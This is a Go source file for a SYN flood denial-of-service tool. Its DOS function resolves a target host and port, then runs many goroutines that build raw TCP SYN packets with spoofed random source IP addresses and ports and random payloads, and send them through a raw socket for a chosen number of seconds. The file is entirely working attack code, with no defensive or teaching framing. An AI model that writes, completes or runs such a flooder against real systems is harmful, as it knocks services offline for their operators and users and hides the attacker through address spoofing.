package synFlood

import (
	"fmt"
	"math/rand"
	"net"
	"os"
	"sync"
	"time"

	"github.com/google/gopacket"
	"github.com/google/gopacket/layers"
	"golang.org/x/net/ipv4"
)

var wg sync.WaitGroup

func DOS(target string, port int, threads int, payloadSize int, duration int) {

	// get ip from domain
	targetaddr, err := net.ResolveTCPAddr("tcp", target+":"+fmt.Sprint(port))
	if err != nil {
		fmt.Println(err)
		os.Exit(1)
	}
	//targetipport := target + ":" + fmt.Sprint(port)

	//srcAddr := &net.IPAddr{IP: net.ParseIP("0.0.0.0")}
	// run for 60 seconds
	ticker := time.NewTicker(time.Duration(duration) * time.Second)

	for i := 0; i < threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for {
				select {
				case <-ticker.C:
					return
				default:
					// create raw packet

					var (
						ipHeader   *ipv4.Header
						packetConn net.PacketConn
						rawConn    *ipv4.RawConn
					)

					srcIps := getIps()
					srcPorts := getPorts()
					//macAddrs := getMacAddrs()
					payload := getRandomPayload(payloadSize)

					tcpPacket := buildTcpPacket(srcPorts[rand.Intn(len(srcPorts))], targetaddr.Port)
					ipPacket := buildIpPacket(srcIps[rand.Intn(len(srcIps))], targetaddr.IP.String())

					if err = tcpPacket.SetNetworkLayerForChecksum(ipPacket); err != nil {
						fmt.Println(err)
						return
					}

					ipHeaderBuf := gopacket.NewSerializeBuffer()
					opts := gopacket.SerializeOptions{
						FixLengths:       true,
						ComputeChecksums: true,
					}

					if err = ipPacket.SerializeTo(ipHeaderBuf, opts); err != nil {
						fmt.Println(err)
						return
					}

					if ipHeader, err = ipv4.ParseHeader(ipHeaderBuf.Bytes()); err != nil {
						fmt.Println(err)
						return
					}

					//ethernetLayer := buildEthernetPacket(macAddrs[rand.Intn(len(macAddrs))], macAddrs[rand.Intn(len(macAddrs))])

					tcpPayloadBuf := gopacket.NewSerializeBuffer()
					pyl := gopacket.Payload(payload)

					if err = gopacket.SerializeLayers(tcpPayloadBuf, opts, tcpPacket, pyl); err != nil {
						fmt.Println(err)
						return
					}

					// send packet
					if packetConn, err = net.ListenPacket("ip4:tcp", "0.0.0.0"); err != nil {
						fmt.Println(err)
						return
					}

					if rawConn, err = ipv4.NewRawConn(packetConn); err != nil {
						fmt.Println(err)
						return
					}

					if err = rawConn.WriteTo(ipHeader, tcpPayloadBuf.Bytes(), nil); err != nil {
						fmt.Println(err)
						return
					}

				}
			}
		}()
	}
	wg.Wait()

}

// generate a random public IP address

func buildIpPacket(srcIpStr, dstIpStr string) *layers.IPv4 {
	return &layers.IPv4{
		SrcIP:    net.ParseIP(srcIpStr).To4(),
		DstIP:    net.ParseIP(dstIpStr).To4(),
		Version:  4,
		Protocol: layers.IPProtocolTCP,
	}
}

func buildTcpPacket(srcPort, dstPort int) *layers.TCP {

	return &layers.TCP{
		SrcPort: layers.TCPPort(srcPort),
		DstPort: layers.TCPPort(dstPort),
		//Window:  1505,
		Window: 14600,
		// Urgent:  0,
		//Seq:     11050,
		Seq: 1105024978,
		// Ack:     0,
		SYN: true,
		ACK: false,
	}
}

func buildEthernetPacket(srcMac, dstMac []byte) *layers.Ethernet {
	return &layers.Ethernet{
		SrcMAC: net.HardwareAddr{srcMac[0], srcMac[1], srcMac[2], srcMac[3], srcMac[4], srcMac[5]},
		DstMAC: net.HardwareAddr{dstMac[0], dstMac[1], dstMac[2], dstMac[3], dstMac[4], dstMac[5]},
	}
}

func getMacAddrs() [][]byte {
	macAddrs := make([][]byte, 0)
	for i := 0; i <= 50; i++ {
		buf := make([]byte, 6)
		_, err := rand.Read(buf)
		if err != nil {
			continue
		}
		macAddrs = append(macAddrs, buf)
	}

	return macAddrs
}

func getRandomPayload(length int) []byte {
	payload := make([]byte, length)
	rand.Read(payload)
	return payload
}

func getIps() []string {
	ips := make([]string, 0)
	for i := 0; i < 20; i++ {
		ips = append(ips, fmt.Sprintf("%d.%d.%d.%d", rand.Intn(256), rand.Intn(256),
			rand.Intn(256), rand.Intn(256)))
	}

	return ips
}

func getPorts() []int {
	ports := make([]int, 0)
	for i := 1024; i <= 65535; i++ {
		ports = append(ports, i)
	}

	return ports
}
